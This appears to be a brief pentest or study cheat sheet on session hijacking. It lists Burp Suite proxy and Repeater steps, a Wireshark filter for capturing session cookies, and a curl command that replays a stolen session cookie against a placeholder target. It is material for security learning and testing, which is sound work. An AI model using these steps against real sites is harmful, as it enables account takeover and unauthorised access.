

```
# Burp Suite — core workflow
# 1. Set browser proxy to 127.0.0.1:8080
# 2. Intercept ON -> capture request
# 3. Send to Repeater -> modify session token/cookie -> resend
# 4. Check response for hijack success

# Wireshark — capture session cookie
http.cookie
-> follow TCP stream to see full HTTP session incl. Cookie header

# Manual cookie replay (via Burp Repeater or curl)
curl -b "sessionid=<stolen_value>" http://target/dashboard
```